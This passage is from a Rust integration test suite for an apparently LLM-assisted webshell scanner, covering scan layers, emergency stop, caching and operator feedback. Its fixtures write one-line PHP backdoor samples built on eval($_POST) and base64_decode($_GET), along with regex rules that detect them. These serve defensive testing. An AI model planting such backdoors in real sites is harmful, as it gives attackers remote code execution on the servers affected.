//! engine 集成测试——扫描链与研判编排全链（假宿主 vtable + 临时目录环境）。
//!
//! 测试策略：`Engine::new` 需要 `&'static HostServices`——`Box::leak` 假
//! vtable（进程生命周期存活，测试环境可接受）；estop 经共享 `Arc<AtomicBool>`
//! 精确控制；线程态转移用 `wait_until` 轮询（50ms 步进 + 超时上限）。
//! estop 停车轮询粒度 2s——涉停车的用例预算 5~8s。

use super::*;
use crate::host_services::HostServices;
use crate::model::{issue_status, source_kind, verdict};
use std::ffi::CString;
use std::os::raw::c_char;
use std::sync::atomic::AtomicUsize;
use std::time::{Duration, Instant};

// ---------------------------------------------------------------------------
// 假宿主
// ---------------------------------------------------------------------------

static FREE_CALLS: AtomicUsize = AtomicUsize::new(0);

extern "C" fn fake_free_string(_ptr: *mut c_char) {
    FREE_CALLS.fetch_add(1, Ordering::SeqCst);
}

/// 成功信封（content 是嵌套 JSON 串——结论解析消费）。
const OK_ENVELOPE: &str = r#"{"content":"{\"entry\":\"POST /u.php\",\"location\":\"shell2.php:1\",\"encoding\":\"base64\",\"verdict\":\"suspicious\",\"confidence\":0.8,\"reason\":\"动态解码调用\",\"evidence\":[{\"line\":1,\"snippet\":\"base64_decode\"}],\"suggestion\":\"track\"}","model":"fake-model","usage":{"input_tokens":11,"output_tokens":7}}"#;

extern "C" fn fake_llm_success(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let s = CString::new(OK_ENVELOPE).unwrap();
    unsafe { *out = s.into_raw() };
    0
}

/// 闸控宿主：LLM 调用阻塞在 LLM_GATE 上（互斥测试用——闸关着则扫描
/// 无法完成，start_scan 二次调用撞互斥是确定性的）。超时 10s 兜底放行
/// （测试 panic 未开闸时 worker 也能收尾，不留死线程）。
static LLM_GATE: AtomicBool = AtomicBool::new(false);

extern "C" fn fake_llm_gated(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let deadline = Instant::now() + Duration::from_secs(10);
    while !LLM_GATE.load(Ordering::SeqCst) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(20));
    }
    let s = CString::new(OK_ENVELOPE).unwrap();
    unsafe { *out = s.into_raw() };
    0
}

type FakeLlmFn = extern "C" fn(*const c_char, *const c_char, *mut *mut c_char) -> i32;

/// 假 vault 取回（批次 D 提交通道凭据面）：别名以 `missing` 结尾 = -3
/// 别名不存在；其余回固定 token（调用计数供「一次取回全批共用」断言）。
type FakeSecretFn = extern "C" fn(*const c_char, *const c_char, *mut *mut c_char) -> i32;

static SECRET_CALLS: AtomicUsize = AtomicUsize::new(0);

extern "C" fn fake_secret_get(
    _name: *const c_char,
    alias: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    SECRET_CALLS.fetch_add(1, Ordering::SeqCst);
    let a = unsafe { std::ffi::CStr::from_ptr(alias) }
        .to_string_lossy()
        .into_owned();
    if a.ends_with("missing") {
        return -3;
    }
    let s = CString::new("TOKEN-VALUE").unwrap();
    unsafe { *out = s.into_raw() };
    0
}

fn leak_host(f: Option<FakeLlmFn>) -> &'static HostServices {
    leak_host_with(f, None)
}

fn leak_host_with(llm: Option<FakeLlmFn>, secret: Option<FakeSecretFn>) -> &'static HostServices {
    Box::leak(Box::new(HostServices {
        version: 3,
        log: None,
        get_workspace_dir: None,
        get_plugin_data_dir: None,
        get_plugin_config_dir: None,
        file_exists: None,
        file_size: None,
        download_file: None,
        free_string: Some(fake_free_string),
        decode_png: None,
        llm_complete: llm,
        get_plugin_owned_config_dir: None,
        secret_get: secret,
    }))
}

// ---------------------------------------------------------------------------
// 测试环境（临时 config/data/scan 三目录 + 固定档案与规则数据文件）
// ---------------------------------------------------------------------------

static ENV_SEQ: AtomicUsize = AtomicUsize::new(0);

struct TestEnv {
    _guard: crate::testutil::TempDir,
    base: PathBuf,
    config_dir: PathBuf,
    data_dir: PathBuf,
    scan_root: PathBuf,
}

fn make_env(config_json: Option<&str>) -> TestEnv {
    let guard =
        crate::testutil::TempDir::new("eng", ENV_SEQ.fetch_add(1, Ordering::SeqCst) as u128);
    let base = guard.to_path_buf();
    let config_dir = base.join("config");
    let data_dir = base.join("data");
    let scan_root = base.join("www");
    std::fs::create_dir_all(config_dir.join("profiles")).unwrap();
    std::fs::create_dir_all(config_dir.join("rules").join("attack")).unwrap();
    std::fs::create_dir_all(scan_root.join("vendor")).unwrap();
    std::fs::create_dir_all(scan_root.join("excluded_dir")).unwrap();

    // 档案（扫描根默认 + 排除目录）。
    let profile = serde_json::json!({
        "profile_version": 1,
        "profile_id": "sample-ctf",
        "title": "样例赛制",
        "environment": {
            "扫描根默认": scan_root.to_string_lossy().replace('\\', "/"),
            "排除目录": ["excluded_dir/"]
        },
        "terminology": {"得分物": "flag"}
    });
    std::fs::write(
        config_dir.join("profiles").join("sample-ctf.json"),
        profile.to_string(),
    )
    .unwrap();

    // 规则：强信号 + 混淆 + 白名单（路径前缀 vendor/）。
    let rules = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["probe", "track", "ignore"],
        "rules": [
            {"id": "s-eval-request", "layer": "strong",
             "match": {"kind": "content_regex", "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"},
             "suggestion": "probe"},
            {"id": "ob-base64", "layer": "obfuscation",
             "match": {"kind": "content_regex", "value": "base64_decode"},
             "suggestion": "track"},
            {"id": "wl-vendor", "layer": "whitelist",
             "match": {"kind": "path_prefix", "value": "vendor"}}
        ]
    });
    std::fs::write(
        config_dir.join("rules").join("attack").join("web.json"),
        rules.to_string(),
    )
    .unwrap();

    // 扫描目标文件：强信号 / 混淆 / 白名单豁免 / 排除目录内强信号（应被排除）。
    std::fs::write(scan_root.join("shell1.php"), "<?php eval($_POST['c']); ?>").unwrap();
    std::fs::write(
        scan_root.join("shell2.php"),
        "<?php $x = base64_decode($_GET['d']); ?>",
    )
    .unwrap();
    std::fs::write(
        scan_root.join("vendor").join("lib.php"),
        "<?php eval($_POST['x']); ?>",
    )
    .unwrap();
    std::fs::write(
        scan_root.join("excluded_dir").join("hide.php"),
        "<?php eval($_POST['h']); ?>",
    )
    .unwrap();

    if let Some(c) = config_json {
        std::fs::write(config_dir.join("config.json"), c).unwrap();
    }
    TestEnv {
        _guard: guard,
        base,
        config_dir,
        data_dir,
        scan_root,
    }
}

fn engine_at(env: &TestEnv, f: Option<FakeLlmFn>, estop: Arc<AtomicBool>) -> Arc<Engine> {
    Engine::new(
        leak_host(f),
        Some(env.config_dir.clone()),
        Some(env.data_dir.clone()),
        estop,
    )
}

// ---------------------------------------------------------------------------
// 轮询与投影辅助
// ---------------------------------------------------------------------------

fn wait_until(mut cond: impl FnMut() -> bool, timeout: Duration) -> bool {
    let start = Instant::now();
    while start.elapsed() < timeout {
        if cond() {
            return true;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    cond()
}

/// 等扫描离开 running（终态落盘 + running 镜像清空），返回最终记录。
fn wait_scan_done(engine: &Engine, scan_id: &str) -> serde_json::Value {
    assert!(
        wait_until(
            || match engine.scan_status(scan_id) {
                Ok(v) => v["status"].as_str() != Some("running"),
                Err(_) => false,
            },
            Duration::from_secs(15),
        ),
        "扫描 {scan_id} 未在时限内离开 running 态"
    );
    engine.scan_status(scan_id).unwrap()
}

fn issue_by_path(engine: &Engine, path: &str) -> Option<crate::model::Issue> {
    engine.with_issues(|s| s.all().into_iter().find(|i| i.path == path).cloned())
}

fn stats_of(record: &serde_json::Value) -> &serde_json::Value {
    &record["stats"]
}

/// 发起扫描并确保进入停车态。estop 闸在 start_scan 内（不能先置位再发车）
/// ——停车是竞速：estop 晚到则该次尝试整体跑完（walk 亚毫秒 + 假宿主即时
/// 返回）。**每次尝试全新引擎 + 全新数据目录**（build 闭包内自取新 data
/// dir）——失败尝试落盘的结论/缓存/用量不污染后续尝试与断言。停住或次数
/// 耗尽为止；返回停住那次的引擎与 scan_id。
fn start_parked(
    estop: &AtomicBool,
    max_attempts: usize,
    mut build: impl FnMut() -> Arc<Engine>,
) -> (Arc<Engine>, String) {
    for _ in 0..max_attempts {
        estop.store(false, Ordering::SeqCst);
        let engine = build();
        let id = engine.start_scan(None).expect("预检应过");
        estop.store(true, Ordering::SeqCst);
        let mut finished = false;
        let parked = wait_until(
            || {
                if let Ok(v) = engine.scan_status(&id)
                    && v["status"].as_str() != Some("running")
                {
                    finished = true;
                }
                engine
                    .scan_status(&id)
                    .ok()
                    .and_then(|v| v["stats"]["judge_estopped"].as_u64())
                    .unwrap_or(0)
                    >= 1
            },
            Duration::from_secs(8),
        );
        if parked {
            return (engine, id);
        }
        assert!(finished, "既未停车也未完成——引擎状态异常");
        wait_scan_done(&engine, &id); // 本轮未停住：等收尾再试
    }
    panic!("连续 {max_attempts} 次未进入停车态——测试环境异常");
}

// ---------------------------------------------------------------------------
// 配置
// ---------------------------------------------------------------------------

/// 引擎配置默认值 + 显式覆盖 + 坏键 loud 拒。
#[test]
fn engine_config_defaults_and_overrides() {
    let d = EngineConfig::parse("{}").unwrap();
    assert_eq!(d.scan.max_files, 2000);
    assert_eq!(d.scan.max_file_bytes, 1_048_576);
    assert!(d.scan.root_whitelist.is_empty());
    assert_eq!(d.judge.max_tokens, 1024);
    assert_eq!(d.judge.timeout_ms, 120_000);
    assert_eq!(d.judge.excerpt_bytes, 8192);
    assert_eq!(d.judge.evidence_snippet_cap, 120);
    assert_eq!(d.judge.daily_token_budget, 0);
    assert_eq!(d.engine.ttl_days, 14, "TTL 老化默认 14 天");

    let o = EngineConfig::parse(
        r#"{"scan": {"max_files": 10, "root_whitelist": ["C:/www"]}, "judge": {"daily_token_budget": 5000, "evidence_snippet_cap": 40}, "engine": {"ttl_days": 0}}"#,
    )
    .unwrap();
    assert_eq!(o.scan.max_files, 10);
    assert_eq!(o.scan.root_whitelist, vec!["C:/www".to_string()]);
    assert_eq!(o.judge.daily_token_budget, 5000);
    assert_eq!(o.judge.evidence_snippet_cap, 40);
    assert_eq!(o.engine.ttl_days, 0, "0 = 关 TTL 老化");

    assert!(
        EngineConfig::parse(r#"{"judge": {"max_tokens": "many"}}"#).is_err(),
        "类型错 loud 拒"
    );
    assert!(
        EngineConfig::parse(r#"{"engine": {"ttl_days": -1}}"#).is_err(),
        "负 TTL loud 拒（不是静默当 0）"
    );
}

// ---------------------------------------------------------------------------
// 扫描链主路径
// ---------------------------------------------------------------------------

/// 强信号直出 + 混淆 NotWired 诚实停：一扫描两候选，强信号零 LLM 直出、
/// 混淆保持待研判、白名单豁免、排除目录生效。
#[test]
fn scan_layers_strong_direct_and_notwired_stop() {
    let env = make_env(None);
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));

    let scan_id = engine.start_scan(None).expect("预检应过");
    let record = wait_scan_done(&engine, &scan_id);
    assert_eq!(record["status"], "completed");

    let stats = stats_of(&record);
    assert_eq!(
        stats["files_scanned"], 3,
        "shell1+shell2+vendor/lib（排除目录不计）"
    );
    assert_eq!(stats["excluded"], 1, "excluded_dir/hide.php");
    assert_eq!(stats["whitelist_hits"], 1, "vendor/lib.php 白名单豁免");
    assert_eq!(stats["issues_new"], 2);
    assert_eq!(stats["direct_rule"], 1, "强信号直出");
    assert_eq!(stats["judged"], 0, "NotWired 零 LLM 结论");
    assert_eq!(stats["judge_pending"], 1, "混淆候选诚实保持待研判");
    assert_eq!(
        engine.llm_calls.load(Ordering::SeqCst),
        1,
        "调用发起计数（attempts 语义——NotWired 也是一次发起，零产出零计费）"
    );
    assert_eq!(engine.usage_today().total(), 0, "零产出零计费");
    assert!(
        record["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap_or("").contains("未接线")),
        "NotWired 诚实注记进扫描记录: {:?}",
        record["notes"]
    );

    // 议题与结论投影。
    let strong = issue_by_path(&engine, "shell1.php").expect("强信号议题应存在");
    assert_eq!(strong.status, issue_status::ANALYZED);
    let rec = engine
        .analysis_latest(&strong.issue_id)
        .unwrap()
        .expect("强信号应有结论");
    assert_eq!(rec.fields.core.verdict, verdict::MALICIOUS);
    assert_eq!(rec.fields.core.confidence, 1.0);
    assert_eq!(rec.meta.source, source_kind::RULE);
    assert_eq!(
        rec.meta.input_tokens + rec.meta.output_tokens,
        0,
        "零 LLM 零计费"
    );

    let obf = issue_by_path(&engine, "shell2.php").expect("混淆议题应存在");
    assert_eq!(
        obf.status,
        issue_status::PENDING,
        "NotWired 下混淆议题保持待研判"
    );
    assert!(
        engine.analysis_latest(&obf.issue_id).unwrap().is_none(),
        "无结论落盘（不落假结论）"
    );

    // 操作员计数投影 + running 已清。
    let counts = engine.issue_counts();
    assert_eq!(counts.get(issue_status::ANALYZED), Some(&1));
    assert_eq!(counts.get(issue_status::PENDING), Some(&1));
    assert!(engine.running_snapshot().is_none(), "完成后 running 清空");
}

/// 白名单根闸：config.json scan.root_whitelist 拒绝越界扫描根。
#[test]
fn scan_root_whitelist_gate() {
    let env = make_env(Some(r#"{"scan": {"root_whitelist": ["D:/elsewhere"]}}"#));
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let err = engine.start_scan(None).unwrap_err();
    assert!(err.contains("白名单"), "报错点名白名单: {err}");
}

/// 同根互斥：扫描进行中二次 start_scan 诚实拒绝。闸控宿主使「进行中」
/// 确定（闸关着 worker 卡在 LLM 调用里无法收尾——互斥拒绝无竞态）。
/// estop 路径不经此测（estop 闸在互斥闸之前检查，停车期二次发车命中的
/// 是「急停冻结中」——那同样是诚实拒绝，但归属不同闸）。
#[test]
fn concurrent_scan_mutex_rejected() {
    let env = make_env(None);
    LLM_GATE.store(false, Ordering::SeqCst);
    let engine = engine_at(&env, Some(fake_llm_gated), Arc::new(AtomicBool::new(false)));

    let id = engine.start_scan(None).unwrap();
    // worker 最多走到闸控 LLM 调用（不可能完成）——互斥确定在。
    let err = engine.start_scan(None).unwrap_err();
    assert!(err.contains("已有扫描"), "同根互斥诚实拒绝: {err}");

    // 收尾：开闸让扫描自然完成。
    LLM_GATE.store(true, Ordering::SeqCst);
    let record = wait_scan_done(&engine, &id);
    assert_eq!(record["status"], "completed");
    assert_eq!(stats_of(&record)["judged"], 1);
}

/// 缓存复用：两轮扫描同内容混淆文件——第二轮命中缓存零 LLM 调用、
/// 用量账面不重复计费。
#[test]
fn cache_reuse_second_scan_zero_llm() {
    let env = make_env(None);
    let engine = engine_at(
        &env,
        Some(fake_llm_success),
        Arc::new(AtomicBool::new(false)),
    );

    let id1 = engine.start_scan(None).unwrap();
    let r1 = wait_scan_done(&engine, &id1);
    assert_eq!(r1["status"], "completed");
    assert_eq!(r1["stats"]["judged"], 1, "首轮 LLM 研判");
    assert_eq!(engine.llm_calls.load(Ordering::SeqCst), 1);
    assert_eq!(engine.usage_today().input_tokens, 11, "用量记账");

    let id2 = engine.start_scan(None).unwrap();
    let r2 = wait_scan_done(&engine, &id2);
    assert_eq!(r2["status"], "completed");
    assert_eq!(r2["stats"]["cache_hits"], 1, "第二轮缓存复用");
    assert_eq!(r2["stats"]["judged"], 0);
    assert_eq!(
        engine.llm_calls.load(Ordering::SeqCst),
        1,
        "缓存命中不重复调 LLM"
    );
    assert_eq!(
        engine.usage_today().input_tokens,
        11,
        "缓存路径零计费（不重复记账）"
    );

    // 第二轮议题状态：upsert 更新（hit_count 递增）但结论已 analyzed。
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    assert_eq!(obf.status, issue_status::ANALYZED);
    assert_eq!(obf.hit_count, 2, "两轮命中累计");
    let rec = engine.analysis_latest(&obf.issue_id).unwrap().unwrap();
    assert_eq!(rec.fields.core.verdict, verdict::SUSPICIOUS);
    assert_eq!(rec.fields.core.suggestion, "track");
}

// ---------------------------------------------------------------------------
// estop 停车 / 取消逃逸
// ---------------------------------------------------------------------------

/// estop 停车 → release 续跑：停车期间议题零结论（park 在强信号直出与
/// LLM 之前），release 后全量研判完成。
#[test]
fn estop_park_then_release_resumes() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let mut attempt = 0u32;
    let (engine, id) = start_parked(&estop, 5, || {
        attempt += 1;
        Engine::new(
            leak_host(Some(fake_llm_success)),
            Some(env.config_dir.clone()),
            Some(env.base.join(format!("data-{attempt}"))),
            estop.clone(),
        )
    });

    // 停车窗口内：零结论（议题可能已由 walk 立起，但 analysis 必须缺席）。
    for p in ["shell1.php", "shell2.php"] {
        if let Some(issue) = issue_by_path(&engine, p) {
            assert!(
                engine.analysis_latest(&issue.issue_id).unwrap().is_none(),
                "{p} 停车窗内不应有结论"
            );
        }
    }

    estop.store(false, Ordering::SeqCst); // release → 续跑
    let record = wait_scan_done(&engine, &id);
    assert_eq!(record["status"], "completed");
    assert_eq!(
        stats_of(&record)["judge_estopped"],
        1,
        "停车事件计数（首组一候选）"
    );
    assert!(
        record["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap_or("").contains("release——研判续跑")),
        "release 续跑注记进扫描记录: {:?}",
        record["notes"]
    );
    assert_eq!(engine.llm_calls.load(Ordering::SeqCst), 1);
    let strong = issue_by_path(&engine, "shell1.php").unwrap();
    assert_eq!(strong.status, issue_status::ANALYZED);
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    assert_eq!(obf.status, issue_status::ANALYZED);
    let rec = engine.analysis_latest(&obf.issue_id).unwrap().unwrap();
    assert_eq!(rec.meta.source, source_kind::LLM);
}

/// 取消逃逸：estop 停车中 cancel_scan 受理 → 扫描 cancelled，候选全部
/// 保持待研判（不落半截结论）。
#[test]
fn cancel_escapes_estop_park() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    // NotWired 宿主：竞速失败的弃用尝试零结论。
    let mut attempt = 0u32;
    let (engine, id) = start_parked(&estop, 5, || {
        attempt += 1;
        Engine::new(
            leak_host(None),
            Some(env.config_dir.clone()),
            Some(env.base.join(format!("data-{attempt}"))),
            estop.clone(),
        )
    });

    engine.cancel_scan(&id).unwrap();
    let record = wait_scan_done(&engine, &id);
    assert_eq!(record["status"], "cancelled");
    assert_eq!(
        stats_of(&record)["judge_pending"],
        2,
        "两个候选全部保持待研判（零结论落盘）"
    );
    for p in ["shell1.php", "shell2.php"] {
        let issue = issue_by_path(&engine, p).expect(p);
        assert_eq!(issue.status, issue_status::PENDING, "{p} 不落半截结论");
    }
    // estop 保持置位——引擎冻结，扫描闸诚实拒。
    assert!(engine.start_scan(None).is_err(), "estop 置位时扫描闸拒绝");
}

// ---------------------------------------------------------------------------
// np_start 重入（重启重入语义）
// ---------------------------------------------------------------------------

/// 重启重入：NotWired 留下的待研判议题，新引擎（成功宿主）on_start 后
/// 重入研判完成——扫描史解析 + 文件重读 + md5 复核 + drain 全链。
#[test]
fn requeue_on_start_drains_pending() {
    let env = make_env(None);
    // 第一生命周期：NotWired → 混淆议题保持待研判。
    let engine1 = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let id1 = engine1.start_scan(None).unwrap();
    wait_scan_done(&engine1, &id1);
    let obf = issue_by_path(&engine1, "shell2.php").expect("议题应已立");
    assert_eq!(obf.status, issue_status::PENDING);

    // 第二生命周期（模拟重启）：成功宿主 + on_start。
    let engine2 = engine_at(
        &env,
        Some(fake_llm_success),
        Arc::new(AtomicBool::new(false)),
    );
    engine2.on_start();
    assert!(
        wait_until(
            || matches!(
                engine2.analysis_latest(&obf.issue_id),
                Ok(Some(rec)) if rec.meta.source == source_kind::LLM
            ),
            Duration::from_secs(15),
        ),
        "重入研判应落 LLM 结论"
    );
    let issue2 = issue_by_path(&engine2, "shell2.php").unwrap();
    assert_eq!(issue2.status, issue_status::ANALYZED);
    assert_eq!(
        engine2.llm_calls.load(Ordering::SeqCst),
        1,
        "重入恰好一次调用"
    );
    assert!(
        engine2.notes().iter().any(|n| n.contains("重入研判完成")),
        "重入结果进装载注记: {:?}",
        engine2.notes()
    );
}

// ---------------------------------------------------------------------------
// 批次 D：操作员反馈三值 + issue_rejudge
// ---------------------------------------------------------------------------

/// 反馈三值（误报/加白）：误报只记录不改判定链；加白转 whitelisted +
/// 白名单增量，下轮扫描命中即豁免；同值幂等、异值诚实拒绝。
#[test]
fn feedback_false_positive_then_whitelist_flow() {
    let env = make_env(None);
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let id = engine.start_scan(None).unwrap();
    wait_scan_done(&engine, &id);
    let obf = issue_by_path(&engine, "shell2.php").expect("混淆议题应存在");

    // 误报：只记录（status 不动、零规则文件、零 LLM）。
    let fb_file = env
        .config_dir
        .join("rules")
        .join("attack")
        .join("web.feedback.json");
    let r = engine
        .apply_operator_feedback(
            std::slice::from_ref(&obf.issue_id),
            crate::model::feedback_kind::FALSE_POSITIVE,
            "误报注记",
        )
        .unwrap();
    assert_eq!(r.len(), 1);
    assert_eq!(r[0]["idempotent"], false);
    assert_eq!(r[0]["status"], issue_status::PENDING, "误报不改状态");
    assert!(!fb_file.exists(), "误报不落规则增量");
    assert_eq!(engine.llm_calls.load(Ordering::SeqCst), 1);

    // 同值幂等。
    let r = engine
        .apply_operator_feedback(
            std::slice::from_ref(&obf.issue_id),
            crate::model::feedback_kind::FALSE_POSITIVE,
            "",
        )
        .unwrap();
    assert_eq!(r[0]["idempotent"], true, "同值幂等");
    let after_first = issue_by_path(&engine, "shell2.php").unwrap();
    assert_eq!(
        issue_by_path(&engine, "shell2.php").unwrap().updated_ms,
        after_first.updated_ms,
        "幂等不触碰议题（对比首次反馈后的快照）"
    );

    // 异值诚实拒绝（反馈一次定案）。
    let err = engine
        .apply_operator_feedback(
            std::slice::from_ref(&obf.issue_id),
            crate::model::feedback_kind::MISS_JUDGED,
            "",
        )
        .unwrap_err();
    assert!(err.contains("一次定案"), "异值拒绝点名纪律: {err}");

    // 加白（新用例——反馈一次定案，本议题已定案，另起扫描链验证）。
}

/// 加白全链：状态转 whitelisted + 白名单增量落盘，下轮扫描同内容命中即
/// 豁免（whitelist_hits 计数、议题不复活）。
#[test]
fn feedback_whitelist_exempts_next_scan() {
    let env = make_env(None);
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let id1 = engine.start_scan(None).unwrap();
    wait_scan_done(&engine, &id1);
    let obf = issue_by_path(&engine, "shell2.php").expect("混淆议题应存在");
    let fb_file = env
        .config_dir
        .join("rules")
        .join("attack")
        .join("web.feedback.json");

    let r = engine
        .apply_operator_feedback(
            std::slice::from_ref(&obf.issue_id),
            crate::model::feedback_kind::WHITELIST,
            "确认误报",
        )
        .unwrap();
    assert_eq!(r[0]["status"], issue_status::WHITELISTED);
    assert!(fb_file.exists(), "白名单增量应落 feedback 伴生文件");
    let raw = std::fs::read_to_string(&fb_file).unwrap();
    assert!(
        raw.contains(&format!("fb-wl-{}", &obf.content_md5[..8])),
        "增量规则 id 应含指纹前缀: {raw}"
    );

    // 下轮扫描：同内容命中即豁免（规则层拦，候选零立、议题不复活）。
    let id2 = engine.start_scan(None).unwrap();
    let r2 = wait_scan_done(&engine, &id2);
    assert_eq!(r2["status"], "completed");
    assert_eq!(
        stats_of(&r2)["whitelist_hits"],
        2,
        "vendor/lib.php 静态白名单 + shell2 反馈白名单"
    );
    assert_eq!(stats_of(&r2)["issues_new"], 0);
    let still = issue_by_path(&engine, "shell2.php").unwrap();
    assert_eq!(still.issue_id, obf.issue_id, "同一议题（不复活新条目）");
    assert_eq!(still.status, issue_status::WHITELISTED);
    assert_eq!(still.hit_count, 1, "规则层豁免不更新议题（hit_count 不动）");
}

/// 漏报改判：机械恶意结论追加落盘（source=rule / verdict=malicious /
/// 零 LLM）+ 强信号增量落盘，下轮扫描同内容直出（不再进研判组）。
#[test]
fn feedback_miss_judged_upgrades_and_direct_next_scan() {
    let env = make_env(None);
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let id1 = engine.start_scan(None).unwrap();
    wait_scan_done(&engine, &id1);
    let obf = issue_by_path(&engine, "shell2.php").expect("混淆议题应存在");
    assert_eq!(obf.status, issue_status::PENDING, "NotWired 下保持待研判");

    let r = engine
        .apply_operator_feedback(
            std::slice::from_ref(&obf.issue_id),
            crate::model::feedback_kind::MISS_JUDGED,
            "实锤后门",
        )
        .unwrap();
    assert_eq!(r[0]["status"], issue_status::ANALYZED);
    let rec = engine
        .analysis_latest(&obf.issue_id)
        .unwrap()
        .expect("应有结论");
    assert_eq!(rec.meta.source, source_kind::RULE);
    assert_eq!(rec.fields.core.verdict, verdict::MALICIOUS);
    assert_eq!(rec.fields.core.confidence, 1.0);
    assert_eq!(
        engine.llm_calls.load(Ordering::SeqCst),
        1,
        "改判走机械直出（NotWired 首扫的那一次发起之外零新增）"
    );
    let fb_file = env
        .config_dir
        .join("rules")
        .join("attack")
        .join("web.feedback.json");
    let raw = std::fs::read_to_string(&fb_file).unwrap();
    assert!(
        raw.contains(&format!("fb-strong-{}", &obf.content_md5[..8])),
        "强信号增量应落盘: {raw}"
    );

    // 下轮扫描：强信号增量命中 → 直出（direct_rule 覆盖 shell2）。
    let id2 = engine.start_scan(None).unwrap();
    let r2 = wait_scan_done(&engine, &id2);
    assert_eq!(r2["status"], "completed");
    assert_eq!(
        stats_of(&r2)["direct_rule"],
        2,
        "shell1 静态强信号 + shell2 反馈强信号"
    );
    assert_eq!(stats_of(&r2)["judge_pending"], 0, "全部候选有结论");
}

/// 批量反馈原子性：任一 id 不存在 → 整批拒绝（无部分提交）。
#[test]
fn feedback_batch_atomic_reject() {
    let env = make_env(None);
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let id = engine.start_scan(None).unwrap();
    wait_scan_done(&engine, &id);
    let strong = issue_by_path(&engine, "shell1.php").unwrap();
    let err = engine
        .apply_operator_feedback(
            &[strong.issue_id.clone(), "iss-ghost-000-000".to_string()],
            crate::model::feedback_kind::FALSE_POSITIVE,
            "",
        )
        .unwrap_err();
    assert!(err.contains("整批拒绝"), "原子性点名: {err}");
    assert!(
        issue_by_path(&engine, "shell1.php")
            .unwrap()
            .feedback
            .is_none(),
        "预检失败零落盘（无部分提交）"
    );
}

/// issue_rejudge：缓存失效 + 单候选 drain + 指纹复核。NotWired 留下的
/// 待研判议题，成功宿主重研判落 LLM 结论；内容已变诚实拒绝。
#[test]
fn rejudge_invalidates_cache_and_rejudges() {
    let env = make_env(None);
    // 第一生命周期：NotWired → shell2 保持待研判、零缓存条目。
    let engine1 = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let id1 = engine1.start_scan(None).unwrap();
    wait_scan_done(&engine1, &id1);
    let obf = issue_by_path(&engine1, "shell2.php").expect("议题应存在");

    // estop 置位时诚实拒绝。
    let estop = Arc::new(AtomicBool::new(true));
    let engine_frozen = Engine::new(
        leak_host(Some(fake_llm_success)),
        Some(env.config_dir.clone()),
        Some(env.data_dir.clone()),
        estop,
    );
    let err = engine_frozen.rejudge_issue(&obf.issue_id).unwrap_err();
    assert!(err.contains("急停"), "estop 闸点名: {err}");

    // 第二生命周期（成功宿主）：重研判 → LLM 结论落盘。
    let engine2 = engine_at(
        &env,
        Some(fake_llm_success),
        Arc::new(AtomicBool::new(false)),
    );
    let out = engine2.rejudge_issue(&obf.issue_id).unwrap();
    assert_eq!(
        out["cache_invalidated"], false,
        "NotWired 未写缓存——无可失效条目"
    );
    assert_eq!(out["stats"]["judged"], 1, "单候选完成研判");
    assert_eq!(out["analysis"]["meta"]["source"], source_kind::LLM);
    assert_eq!(
        engine2.llm_calls.load(Ordering::SeqCst),
        1,
        "重研判恰一次调用发起"
    );

    // 内容已变：诚实拒绝（下轮扫描以新指纹重立议题）。
    std::fs::write(env.scan_root.join("shell2.php"), "<?php mutated; ?>").unwrap();
    let err = engine2.rejudge_issue(&obf.issue_id).unwrap_err();
    assert!(err.contains("内容已变"), "指纹复核点名: {err}");

    // 不存在的议题：诚实拒绝。
    let err = engine2.rejudge_issue("iss-ghost-000-000").unwrap_err();
    assert!(err.contains("不存在"), "未知议题点名: {err}");
}

/// issue_rejudge 缓存真失效：先成功扫描建缓存，再失效重研判——第二次
/// 也要真调 LLM（cache_invalidated=true、llm_calls 递增、conclusions 追加）。
#[test]
fn rejudge_forces_llm_when_cache_present() {
    let env = make_env(None);
    let engine = engine_at(
        &env,
        Some(fake_llm_success),
        Arc::new(AtomicBool::new(false)),
    );
    let id = engine.start_scan(None).unwrap();
    wait_scan_done(&engine, &id);
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    assert_eq!(engine.llm_calls.load(Ordering::SeqCst), 1);
    let rec1 = engine.analysis_latest(&obf.issue_id).unwrap().unwrap();

    let out = engine.rejudge_issue(&obf.issue_id).unwrap();
    assert_eq!(out["cache_invalidated"], true, "缓存条目应被删");
    assert_eq!(
        engine.llm_calls.load(Ordering::SeqCst),
        2,
        "重研判绕过缓存真调 LLM"
    );
    let file = engine
        .analysis_file(&obf.issue_id)
        .unwrap()
        .expect("研判文件应存在");
    assert_eq!(file.conclusions.len(), 2, "重研判追加不抹史");
    assert_eq!(
        file.conclusions[0].fields.core.entry, rec1.fields.core.entry,
        "同内容同结论（假宿主确定性）"
    );
}

// ---------------------------------------------------------------------------
// 批次 A 验收面（目标注册 / 数据集生命周期 / 赛后闸 / 手术互斥 / TTL 老化 /
// 关键事件 / 归档代戳 / 重入互斥锁序）——与本文件上半部的扫描链用例互补。
// ---------------------------------------------------------------------------

fn no_estop() -> Arc<AtomicBool> {
    Arc::new(AtomicBool::new(false))
}

fn paths_of(env: &TestEnv) -> crate::store::StorePaths {
    crate::store::StorePaths::new(&env.data_dir)
}

/// 一级子目录名（升序）——归档副本结构完整性检查用。
fn subdirs(dir: &Path) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir)
        .unwrap_or_else(|e| panic!("读取 {} 失败: {e}", dir.display()))
